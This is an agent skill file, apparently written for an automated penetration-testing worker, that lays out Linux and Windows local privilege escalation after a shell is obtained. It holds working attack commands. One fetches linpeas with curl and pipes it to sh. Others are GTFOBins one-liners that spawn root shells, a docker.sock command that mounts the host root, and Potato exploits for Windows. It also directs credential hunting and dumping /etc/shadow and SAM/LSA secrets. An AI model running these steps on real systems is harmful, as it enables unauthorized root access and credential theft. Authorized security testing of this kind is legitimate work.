---
name: local-privesc
description: "Invoke skill after a shell lands on a Linux or Windows host: linpeas/winPEAS triage, SUID and capabilities, sudo rules, cron and systemd timers, kernel and service paths, credential hunting, container escape, and the escalation to root/SYSTEM."
---

# Local privilege escalation

Exploitation / Privilege Escalation. Companion to `command-injection`, `lfi-traversal`, `active-directory`. A shell is not a finding — root is. Standing finding quality gates apply.

## Boundaries

- Enumerate before you exploit. A privesc attempt that fails leaves logs; a privesc attempt informed by enumeration does not.
- Never run a kernel exploit on a production host without noting the reboot risk in the fact.
- Record the exact command, the before/after `id`, and the escalation path in the fact. `uid=0` output is the evidence.
- The worker rootfs is read-only: stage everything under `/tmp` or `/home/exec`.

## Phase 1: triage in one shot

```bash
# Linux — full triage, no interaction
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh 2>&1 | tee /tmp/pe.txt
# or from the worker's own copy
linpeas -a 2>&1 | tee /tmp/pe.txt
```

```powershell
# Windows
.\winPEASx64.exe quiet cmd searchfast filesinfo > C:\Windows\Temp\pe.txt
```

Read the red/yellow block first. linpeas ranks by exploitability — do not re-derive what it already flagged.

## Phase 2: manual checks that matter

| Class | Linux | Windows |
|---|---|---|
| SUID/SGID | `find / -perm -4000 -type f 2>/dev/null` → GTFOBins | — |
| Capabilities | `getcap -r / 2>/dev/null` (`cap_setuid`, `cap_dac_read_search`) | — |
| sudo | `sudo -l` — NOPASSWD, wildcards, `env_keep`, script args | — |
| Cron/timers | `cat /etc/crontab /etc/cron.*/*`, `systemctl list-timers` | `schtasks /query /fo LIST /v` |
| Writable service | unit file or binary writable by current user | unquoted service path, weak `%PATH%` dir ACL |
| Credentials | `.bash_history`, `~/.ssh`, `wp-config.php`, `.env`, `config/*.yml` | `cmdkey /list`, `reg query HKLM\...\Winlogon`, unattend.xml |
| Kernel | `uname -a` vs known CVEs (Dirty Pipe, PwnKit, Baron Samedit) | `systeminfo` → missing hotfix list |
| Container | `/.dockerenv`, `capsh --print`, mounted `docker.sock` | — |

## Phase 3: exploit the cheapest path

Order: misconfiguration → credential → sudo/capability → service → kernel. Kernel last, it is the most fragile.

```bash
# GTFOBins pattern — SUID/capability binary that can spawn or read
/usr/bin/find . -exec /bin/sh -p \; -quit
# sudo wildcard
sudo /usr/bin/awk 'BEGIN{system("/bin/sh")}'
# docker group / socket
docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt sh
# no docker CLI in the worker image — run this on the target, or curl the socket API
```

Windows: `PrintSpoofer`/`GodPotato` for SeImpersonate, `JuicyPotato` on older builds, always matching the OS build.

## Phase 4: container escape

`docker.sock` mounted → run a privileged container with the host root mounted. `--privileged` → mount the host disk. `cap_sys_admin` → `mount` the host device. cgroup `release_agent` on cgroup v1. Kernel exploit inside the container works against the host kernel.

## Phase 5: consolidate

- Prove persistence of access: re-run `id` in a fresh shell, not the escalated one.
- Dump what the new privilege unlocks: `/etc/shadow`, SAM/LSA secrets, cloud metadata credentials, other users' home dirs, the app's DB config.
- Hand the credential or hash to `active-directory` if the host is domain-joined.
- `record_capability` with the escalation path so the planner stops re-testing it.

## Tools

`linpeas` and `winPEASx64.exe` (both in image — the `.exe` is Windows-side, copy it to the target), `pspy` (cron watching without root — **not in image**, drop it to the target or poll `/proc` by hand), `linux-exploit-suggester` (**not in image**; `searchsploit` on the kernel version is the in-image substitute), `GTFOBins` (reference), `PrintSpoofer`/`GodPotato` (Windows-side, not in image), `metasploit` `local_exploit_suggester`.

## Completion self-check

- [ ] Triage output read, not just collected
- [ ] Every flagged class either exploited or explicitly ruled out with a reason
- [ ] `id` before and after captured
- [ ] Escalation path recorded as a fact with the exact command
- [ ] Credentials found are recorded, not just used

## Worker checklist (every run)

- [ ] Confirm the shell is stable and the user context (`id`, `whoami /priv`)
- [ ] Stage linpeas/winPEAS under `/tmp` or `/home/exec`, never the read-only rootfs
- [ ] Run triage, read the ranked block, pick the cheapest path
- [ ] Exploit, capture before/after proof
- [ ] `record_capability` + `record_fact` with the path and the command
- [ ] If root/SYSTEM: dump credentials and hand off to `active-directory` when domain-joined

## Penetration testing checklist

- [ ] SUID/SGID and capabilities enumerated
- [ ] `sudo -l` reviewed for NOPASSWD and wildcards
- [ ] Cron, timers, and scheduled tasks reviewed for writable targets
- [ ] Service binaries and unit files checked for weak permissions
- [ ] Credential files and history searched
- [ ] Kernel and patch level compared against known CVEs
- [ ] Container markers checked and escape paths tested
- [ ] Escalation proven with `id`/`whoami /priv` output
- [ ] Post-escalation credential dump performed
- [ ] Reboot risk noted for any kernel exploit
